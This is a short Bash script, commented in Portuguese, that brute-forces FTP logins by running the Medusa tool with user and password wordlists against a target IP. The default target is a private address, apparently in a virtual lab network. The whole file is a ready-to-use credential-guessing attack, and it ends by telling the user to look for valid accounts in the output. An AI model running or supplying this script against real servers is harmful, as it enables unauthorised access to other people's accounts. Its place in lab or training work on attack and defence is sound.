#!/bin/bash
# Força bruta em FTP usando Medusa
# Uso: ./bruteforce_ftp.sh <IP_ALVO>

ALVO=${1:-192.168.56.20}
USERS="../wordlists/users.txt"
PASSWORDS="../wordlists/passwords.txt"

echo "[*] Iniciando ataque de força bruta FTP contra $ALVO ..."
medusa -h "$ALVO" -U "$USERS" -P "$PASSWORDS" -M ftp -t 4

echo "[*] Finalizado. Verifique a saída acima para credenciais válidas (ACCOUNT FOUND)."
